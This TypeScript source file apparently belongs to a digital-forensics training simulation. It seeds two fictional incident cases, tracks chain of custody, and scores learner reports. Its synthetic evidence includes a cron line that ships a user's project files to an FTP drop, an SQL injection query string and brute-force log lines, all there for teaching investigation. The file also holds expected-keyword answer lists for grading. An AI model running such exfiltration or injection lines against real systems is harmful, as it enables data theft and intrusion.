import { ForensicCase, ForensicEvidenceItem, ForensicReport, SimulationState } from '../types.js';
import { md5Hex, sha256Hex } from '../utils/hash.js';
import { isoNow, makeId } from '../utils/common.js';
import { emitSocEvent } from '../events/eventEngine.js';

function evidence(
  id: string,
  name: string,
  path: string,
  hostId: string,
  type: ForensicEvidenceItem['type'],
  content: string,
  macb: ForensicEvidenceItem['macb'],
  owner: string,
  permissions: string,
  suspicious: boolean,
  tags: string[],
  suspiciousReason?: string
): ForensicEvidenceItem {
  return {
    id,
    name,
    path,
    hostId,
    type,
    sizeBytes: content.length,
    content,
    macb,
    owner,
    permissions,
    sha256: sha256Hex(content),
    md5: md5Hex(content),
    suspicious,
    suspiciousReason,
    tags,
  };
}

export function createSeedForensicCases(): Record<string, ForensicCase> {
  const case1Items: ForensicEvidenceItem[] = [
    evidence(
      'ev-c1-cron',
      'sys_cache_sync',
      '/etc/cron.d/sys_cache_sync',
      'corp-ws-alice',
      'file',
      `# Scheduled persistence entry discovered on ws-alice\n*/15 * * * * root /tmp/.sync_agent --archive /home/alice/projects --dest ftp://10.42.0.20/drop\n`,
      { modified: '2026-12-28T08:10:44.000Z', accessed: '2026-12-28T08:15:01.000Z', changed: '2026-12-28T08:10:44.000Z', born: '2026-12-28T08:10:44.000Z' },
      'root:root',
      '-rw-r--r--',
      true,
      ['persistence', 'cron', 'suspicious'],
      'Executes a hidden binary located inside /tmp every 15 minutes and stages data to anonymous FTP.'
    ),
    evidence(
      'ev-c1-auth',
      'auth.log',
      '/var/log/auth.log',
      'corp-web',
      'log',
      [
        'Dec 28 08:09:11 web01 sshd[1821]: Failed password for invalid user admin from 10.42.0.30 port 49112 ssh2',
        'Dec 28 08:09:14 web01 sshd[1821]: Failed password for invalid user admin from 10.42.0.30 port 49113 ssh2',
        'Dec 28 08:09:17 web01 sshd[1821]: Failed password for invalid user root from 10.42.0.30 port 49114 ssh2',
        'Dec 28 08:09:20 web01 sshd[1821]: Failed password for svc_backup from 10.42.0.30 port 49115 ssh2',
        'Dec 28 08:09:24 web01 sshd[1825]: Accepted password for svc_backup from 10.42.0.30 port 49120 ssh2',
      ].join('\n'),
      { modified: '2026-12-28T08:09:24.000Z', accessed: '2026-12-28T08:16:00.000Z', changed: '2026-12-28T08:09:24.000Z', born: '2026-12-28T00:00:00.000Z' },
      'root:adm',
      '-rw-r-----',
      true,
      ['ssh', 'brute-force', 'auth'],
      'Repeated SSH login failures followed immediately by a successful login for legacy account svc_backup.'
    ),
    evidence(
      'ev-c1-archive',
      '.cache_export.tar',
      '/tmp/.cache_export.tar',
      'corp-ws-alice',
      'archive',
      'SYNTHETIC_ARCHIVE_HEADER::employees_q4.csv::projects_roadmap.pdf::sha256_marker=cf-ws-alice-001',
      { modified: '2026-12-28T08:13:20.000Z', accessed: '2026-12-28T08:14:00.000Z', changed: '2026-12-28T08:13:20.000Z', born: '2026-12-28T08:13:18.000Z' },
      'alice:alice',
      '-rw-rw-rw-',
      true,
      ['staging', 'hidden', 'exfil-sim'],
      'Hidden world-writable archive created in /tmp containing synthetic Q4 finance filenames.'
    ),
    evidence(
      'ev-c1-proc',
      'ps_snapshot.txt',
      '/evidence/ps_snapshot.txt',
      'corp-ws-alice',
      'process',
      'PID 2844 | USER alice | CPU 3.8% | CMD /tmp/.sync_agent --watch /home/alice/projects\nPID 1024 | USER kali  | CPU 1.2% | CMD /bin/zsh -l\n',
      { modified: '2026-12-28T08:14:32.000Z', accessed: '2026-12-28T08:14:32.000Z', changed: '2026-12-28T08:14:32.000Z', born: '2026-12-28T08:14:32.000Z' },
      'root:root',
      '-r--r--r--',
      true,
      ['process', 'memory'],
      'Suspicious background process executing directly out of /tmp/.sync_agent.'
    ),
    evidence(
      'ev-c1-hosts',
      'hosts',
      '/etc/hosts',
      'corp-ws-alice',
      'metadata',
      '127.0.0.1 localhost\n10.42.0.15 web01.meridian.sim\n10.42.0.20 files01.meridian.sim\n10.42.0.25 db01.meridian.sim\n',
      { modified: '2026-11-12T10:00:00.000Z', accessed: '2026-12-28T08:05:00.000Z', changed: '2026-11-12T10:00:00.000Z', born: '2026-08-01T09:00:00.000Z' },
      'root:root',
      '-rw-r--r--',
      false,
      ['baseline', 'network'],
      undefined
    ),
  ];

  const case2Items: ForensicEvidenceItem[] = [
    evidence(
      'ev-c2-web',
      'web01_access.log',
      '/var/log/apache2/access.log',
      'corp-web',
      'log',
      [
        '10.42.0.30 - - [28/Dec/2026:08:04:10] "GET /admin-backup/config.bak HTTP/1.1" 200 842',
        '10.42.0.30 - - [28/Dec/2026:08:04:22] "GET /robots.txt HTTP/1.1" 200 124',
        '10.42.0.30 - - [28/Dec/2026:08:06:15] "GET /search?q=%27%20OR%201%3D1-- HTTP/1.1" 200 4120',
      ].join('\n'),
      { modified: '2026-12-28T08:06:15.000Z', accessed: '2026-12-28T08:20:00.000Z', changed: '2026-12-28T08:06:15.000Z', born: '2026-12-28T00:00:00.000Z' },
      'www-data:adm',
      '-rw-r-----',
      true,
      ['web', 'recon', 'sqli'],
      'Shows initial backup file discovery followed by an HTTP SQL injection attempt.'
    ),
    evidence(
      'ev-c2-db',
      'postgres_audit.log',
      '/var/log/postgresql/audit.log',
      'corp-db',
      'log',
      [
        '2026-12-28 08:11:40 UTC FATAL: password authentication failed for user "postgres" from 10.42.0.30',
        '2026-12-28 08:12:04 UTC LOG: connection authorized: user=svc_backup database=meridian_corp',
        '2026-12-28 08:12:28 UTC AUDIT: SELECT * FROM employees; rows=4 (unusual bulk query)',
      ].join('\n'),
      { modified: '2026-12-28T08:12:28.000Z', accessed: '2026-12-28T08:22:00.000Z', changed: '2026-12-28T08:12:28.000Z', born: '2026-12-28T00:00:00.000Z' },
      'postgres:postgres',
      '-rw-------',
      true,
      ['database', 'lateral-movement'],
      'Direct login to PostgreSQL from workstation ws-alice using svc_backup followed by bulk table read.'
    ),
    evidence(
      'ev-c2-ftp',
      'vsftpd.log',
      '/var/log/vsftpd.log',
      'corp-files',
      'log',
      'Dec 28 08:13:55 files01 vsftpd: [10.42.0.30] ANON LOGIN OK\nDec 28 08:14:02 files01 vsftpd: [10.42.0.30] STOR /drop/.cache_export.tar (96 bytes)\n',
      { modified: '2026-12-28T08:14:02.000Z', accessed: '2026-12-28T08:14:10.000Z', changed: '2026-12-28T08:14:02.000Z', born: '2026-12-28T00:00:00.000Z' },
      'root:root',
      '-rw-------',
      true,
      ['ftp', 'staging'],
      'Anonymous FTP accepted upload of the staged archive from ws-alice.'
    ),
    evidence(
      'ev-c2-tamper',
      'syslog_trunc_alert.txt',
      '/var/log/forensics/syslog_trunc_alert.txt',
      'corp-ws-alice',
      'metadata',
      'ALERT: Attempted log truncation command detected via history buffer (truncated=blocked by append-only SIEM forwarding).\nOriginal copy preserved at soc01.meridian.sim.\n',
      { modified: '2026-12-28T08:15:40.000Z', accessed: '2026-12-28T08:16:12.000Z', changed: '2026-12-28T08:15:40.000Z', born: '2026-12-28T08:15:40.000Z' },
      'root:adm',
      '-r--r--r--',
      true,
      ['log-tampering', 'siem'],
      'Demonstrates why centralized append-only logging prevents attackers from erasing tracks.'
    ),
  ];

  return {
    'case-ws-alice': {
      id: 'case-ws-alice',
      code: 'CF-DFIR-001',
      title: 'Compromised Workstation (ws-alice)',
      envId: 'corporate',
      difficulty: 'Intermediate',
      summary:
        'Investigate synthetic workstation ws-alice.meridian.sim after SOC flagged repeated SSH failures, a suspicious scheduled task, and a hidden archive in /tmp.',
      compromisedHosts: ['corp-ws-alice', 'corp-web'],
      evidenceItems: case1Items,
      collectedEvidenceIds: [],
      custodyLog: [],
      notes: '',
      expectedKeywords: ['cron', 'ssh', 'svc_backup', 'archive', 'hash', 'mfa', 'ftp'],
      xpReward: 250,
      timeline: [
        { id: 'tl-1-1', timestamp: '2026-12-28T08:02:00.000Z', hostId: 'corp-ws-alice', source: 'syslog', event: 'Routine synthetic log rotation completed', severity: 'info', suspicious: false, flaggedByUser: false },
        { id: 'tl-1-2', timestamp: '2026-12-28T08:09:11.000Z', hostId: 'corp-web', source: 'auth.log', event: 'Multiple failed SSH logins from 10.42.0.30', severity: 'high', suspicious: true, flaggedByUser: false },
        { id: 'tl-1-3', timestamp: '2026-12-28T08:09:24.000Z', hostId: 'corp-web', source: 'auth.log', event: 'Accepted password for legacy account svc_backup', severity: 'high', suspicious: true, flaggedByUser: false },
        { id: 'tl-1-4', timestamp: '2026-12-28T08:10:44.000Z', hostId: 'corp-ws-alice', source: 'cron', event: 'Created /etc/cron.d/sys_cache_sync executing /tmp/.sync_agent', severity: 'critical', suspicious: true, flaggedByUser: false },
        { id: 'tl-1-5', timestamp: '2026-12-28T08:13:20.000Z', hostId: 'corp-ws-alice', source: 'filesystem', event: 'Hidden archive /tmp/.cache_export.tar created (0666)', severity: 'high', suspicious: true, flaggedByUser: false },
        { id: 'tl-1-6', timestamp: '2026-12-28T08:14:32.000Z', hostId: 'corp-ws-alice', source: 'edr', event: 'PID 2844 (/tmp/.sync_agent) initiated outbound FTP transfer to files01', severity: 'critical', suspicious: true, flaggedByUser: false },
      ],
    },
    'case-meridian-breach': {
      id: 'case-meridian-breach',
      code: 'CF-DFIR-002',
      title: 'Multi-Host Incident Investigation',
      envId: 'corporate',
      difficulty: 'Advanced',
      summary:
        'Reconstruct a coordinated simulated security incident crossing web01, ws-alice, db01, and files01. Correlate web logs, database audit entries, FTP staging, and log tampering alerts.',
      compromisedHosts: ['corp-web', 'corp-ws-alice', 'corp-db', 'corp-files'],
      evidenceItems: case2Items,
      collectedEvidenceIds: [],
      custodyLog: [],
      notes: '',
      expectedKeywords: ['backup', 'sql', 'postgres', 'firewall', 'ftp', 'siem', 'tamper', 'segmentation'],
      xpReward: 400,
      timeline: [
        { id: 'tl-2-1', timestamp: '2026-12-28T08:04:10.000Z', hostId: 'corp-web', source: 'apache2', event: 'Backup config file /admin-backup/config.bak downloaded', severity: 'high', suspicious: true, flaggedByUser: false },
        { id: 'tl-2-2', timestamp: '2026-12-28T08:06:15.000Z', hostId: 'corp-web', source: 'apache2', event: 'SQL injection query executed on /search endpoint', severity: 'critical', suspicious: true, flaggedByUser: false },
        { id: 'tl-2-3', timestamp: '2026-12-28T08:11:40.000Z', hostId: 'corp-db', source: 'postgresql', event: 'Direct failed postgres auth from workstation 10.42.0.30', severity: 'high', suspicious: true, flaggedByUser: false },
        { id: 'tl-2-4', timestamp: '2026-12-28T08:12:28.000Z', hostId: 'corp-db', source: 'postgresql', event: 'Bulk SELECT * FROM employees executed by svc_backup', severity: 'critical', suspicious: true, flaggedByUser: false },
        { id: 'tl-2-5', timestamp: '2026-12-28T08:14:02.000Z', hostId: 'corp-files', source: 'vsftpd', event: 'Anonymous FTP accepted .cache_export.tar upload', severity: 'high', suspicious: true, flaggedByUser: false },
        { id: 'tl-2-6', timestamp: '2026-12-28T08:15:40.000Z', hostId: 'corp-ws-alice', source: 'siem', event: 'Log truncation attempt blocked by remote SIEM forwarding', severity: 'critical', suspicious: true, flaggedByUser: false },
      ],
    },
  };
}

export function collectEvidenceItem(
  state: SimulationState,
  caseId: string,
  evidenceId: string,
  note = 'Preserved into read-only evidence bag with SHA-256 verification.'
): { ok: boolean; error?: string } {
  const c = state.forensicCases[caseId];
  if (!c) return { ok: false, error: 'Forensic case not found.' };
  const item = c.evidenceItems.find((e) => e.id === evidenceId);
  if (!item) return { ok: false, error: 'Evidence item not found.' };

  if (!c.collectedEvidenceIds.includes(evidenceId)) {
    c.collectedEvidenceIds.push(evidenceId);
    c.custodyLog.unshift({
      id: makeId('coc'),
      evidenceId: item.id,
      evidenceName: item.name,
      action: 'collected',
      actor: state.settings.learnerName || 'CyberForge Analyst',
      timestamp: isoNow(),
      sha256: item.sha256,
      note,
    });
    emitSocEvent(state, {
      envId: c.envId,
      sourceIp: '10.42.0.5',
      destIp: '10.42.0.50',
      protocol: 'DFIR',
      hostId: item.hostId,
      category: 'forensics',
      eventType: 'EVIDENCE_COLLECTED',
      severity: 'info',
      summary: `Evidence collected (${c.code}): ${item.name}`,
      rawLog: `CHAIN_OF_CUSTODY case=${c.code} file=${item.path} sha256=${item.sha256.slice(0, 16)}...`,
      suspicious: false,
    });
  }
  return { ok: true };
}

export function hashEvidenceItem(
  state: SimulationState,
  caseId: string,
  evidenceId: string
): { sha256: string; md5: string } | null {
  const c = state.forensicCases[caseId];
  const item = c?.evidenceItems.find((e) => e.id === evidenceId);
  if (!c || !item) return null;
  c.custodyLog.unshift({
    id: makeId('coc'),
    evidenceId: item.id,
    evidenceName: item.name,
    action: 'hashed',
    actor: state.settings.learnerName || 'CyberForge Analyst',
    timestamp: isoNow(),
    sha256: item.sha256,
    note: 'Integrity checksum calculated during forensic examination.',
  });
  return { sha256: item.sha256, md5: item.md5 };
}

export function toggleTimelineFlag(state: SimulationState, caseId: string, entryId: string): boolean {
  const c = state.forensicCases[caseId];
  const entry = c?.timeline.find((t) => t.id === entryId);
  if (!entry) return false;
  entry.flaggedByUser = !entry.flaggedByUser;
  return true;
}

export function submitForensicReport(
  state: SimulationState,
  caseId: string,
  payload: {
    executiveSummary: string;
    rootCause: string;
    impactAssessment: string;
    containmentActions: string;
    preventionRecommendations: string;
  }
): ForensicReport | null {
  const c = state.forensicCases[caseId];
  if (!c) return null;

  const combined = Object.values(payload).join(' ').toLowerCase();
  const matchedKeywords = c.expectedKeywords.filter((kw) => combined.includes(kw));
  const collectedRatio = c.collectedEvidenceIds.length / Math.max(1, c.evidenceItems.filter((e) => e.suspicious).length);
  const flaggedCount = c.timeline.filter((t) => t.flaggedByUser && t.suspicious).length;
  const totalSuspiciousTl = Math.max(1, c.timeline.filter((t) => t.suspicious).length);

  let score = 20;
  score += Math.min(30, Math.round(collectedRatio * 30));
  score += Math.min(20, Math.round((flaggedCount / totalSuspiciousTl) * 20));
  score += Math.min(20, Math.round((matchedKeywords.length / Math.max(1, c.expectedKeywords.length)) * 20));
  if (payload.executiveSummary.trim().length > 30 && payload.preventionRecommendations.trim().length > 30) score += 10;
  score = Math.min(100, score);

  const feedback: string[] = [];
  if (collectedRatio < 1) feedback.push('Collect all suspicious evidence artifacts into the Chain of Custody for a complete record.');
  else feedback.push('All suspicious artifacts properly preserved and hashed.');
  if (flaggedCount < totalSuspiciousTl) feedback.push(`Flagged ${flaggedCount}/${totalSuspiciousTl} suspicious timeline events — review remaining timestamps.`);
  else feedback.push('Complete suspicious event timeline accurately reconstructed.');
  if (matchedKeywords.length >= 3) feedback.push(`Strong root-cause terminology covered (${matchedKeywords.join(', ')}).`);
  else feedback.push(`Consider addressing key technical indicators: ${c.expectedKeywords.slice(0, 4).join(', ')}.`);

  const report: ForensicReport = {
    caseId: c.id,
    caseTitle: c.title,
    ...payload,
    submittedAt: isoNow(),
    score,
    feedback,
    evidenceCollectedCount: c.collectedEvidenceIds.length,
    timelineFlaggedCount: flaggedCount,
  };
  c.report = report;
  return report;
}
